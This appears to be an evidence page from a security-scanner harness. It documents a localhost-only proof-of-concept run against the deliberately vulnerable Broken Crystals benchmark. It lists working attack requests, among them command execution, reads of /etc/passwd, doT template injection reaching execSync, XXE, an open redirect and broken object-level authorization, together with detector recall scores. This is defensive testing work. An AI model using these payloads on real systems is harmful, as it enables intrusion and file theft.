# Broken Crystals lab evidence

Local-only run against the intentionally vulnerable Broken Crystals benchmark.
No target outside `127.0.0.1` was touched.

- App: `neuralegion/brokencrystals@sha256:3bc197f0e932...`
- Client: `neuralegion/brokencrystals-client@sha256:9f48285f1077...`
- UI: `http://127.0.0.1:3000`
- Harness commit: `07d14ca`

## Confirmed issues

Eight issues were reproduced unauthenticated with `poc.py`; four more were
reproduced with the seeded `admin`/`user` accounts via `poc_authz.py`.

| Severity | Issue | Request |
|---|---|---|
| CRITICAL | OS command execution (`id`) | `GET /api/spawn?command=id` |
| CRITICAL | File read via command execution | `GET /api/spawn?command=cat%20/etc/passwd` |
| CRITICAL | Arbitrary file read / traversal | `GET /api/file?path=/etc/passwd&type=text/plain` |
| CRITICAL | doT SSTI, expression evaluation | `POST /api/render` body `{{=7*7}}` |
| CRITICAL | doT SSTI to JavaScript execution | `POST /api/render` body `{{= ...execSync("id")... }}` |
| CRITICAL | XXE file read | `POST /api/metadata` external entity |
| HIGH | Secret exposure (DB URL, Google key) | `GET /api/config` |
| HIGH | Open redirect | `GET /api/goto?url=https://evil.example` |

The PoC uses `{{=7*7}}`; the harness detector uses the derived
`{{=7331*7}}` -> `51317` so ordinary page content cannot satisfy it.

The `/api/spawn` endpoint is not shell-based: it splits the value and calls
`spawn(exec, args)`. Shell-metacharacter payloads therefore miss it, which is
why `cmd_injection` gained a configurable `direct: true` mode with
`baseline`/`control` values.

## Multi-identity authorization

`poc_authz.py` logs in as `admin` and `user` and proves the differential:

| Check | Result |
|---|---|
| owner `GET /api/v2/userinfo/admin` | 200 (control) |
| tester `GET /api/v2/userinfo/admin` | 200 with admin JSON (BOLA) |
| anonymous `GET /api/v2/userinfo/admin` | 403 (control) |
| anonymous `GET /api/users/fullinfo/admin` | 200 with full record (unauth exposure) |
| tester `GET /api/users/one/admin/adminpermission` | 200 `{"isAdmin":true}` (BOLA) |
| tester `GET /api/users/id/1` | 200 admin record (BOLA) |
| tester `GET /api/v2/userinfo/user` | 200 own record (control; token is not ignored) |

The harness `authz` module reports six CRITICAL findings from this config.
Card and phone values are redacted in the evidence.

## Ground-truth bench

`../expected/brokencrystals-expected.json` is independent of the PoC: it cites
the Broken Crystals vulnerability list and includes documented issues the
harness does not currently detect. `bench.py` scores the committed
`harness-findings.json` (actual detector output), not `poc-results.json`:

```bash
python3 bench.py
# expected=25 required=11 required_hit=11 gaps_open=14 extras=0
# total_recall=44%
```

Required expectations gate the run; documented gaps are reported separately
so recall is not pinned to whatever the harness already finds. The PoC's
12/12 reproduction is a separate check.

## Reproduce

```bash
# 1. Start the local stack (compose file from vulnerable-apps/brokencrystals-demo)
cd /path/to/brokencrystals-demo
docker compose -f docker-compose.yaml up -d

# 2. Run the PoC and build the evidence page
cd examples/labs/evidence/brokencrystals
python3 poc.py --base http://127.0.0.1:3000

# 3. Capture screenshots (requires Chrome + Playwright)
python3 screenshots.py --base http://127.0.0.1:3000
```

`poc.py` only executes `id`, reads `/etc/passwd`, and evaluates `7*7`. Secrets
from `/api/config` are redacted before they are written to the HTML/JSON.

## Harness coverage

- `injection` detects the XXE on `/api/metadata` as `CRITICAL XXE LFI`.
- `injection` now detects body SSTI on `/api/render`.
- `cmd_injection` with `direct: true` detects `/api/spawn` execution.
- `test_path_traversal` detects `/api/file?path=/etc/passwd`.
- `test_open_redirect` detects `/api/goto?url=`.

## Screenshots

- [Overview — all eight confirmed findings](screenshots/01-overview.png)
- [Direct command execution](screenshots/02-command-execution.png)
- [Arbitrary file read](screenshots/03-arbitrary-file-read.png)
- [SSTI expression evaluation](screenshots/04-ssti-math.png)
- [SSTI to JavaScript execution](screenshots/05-ssti-rce.png)
- [XXE file read](screenshots/06-xxe.png)
- [Multi-identity BOLA/BFLA](screenshots/07-bola.png)
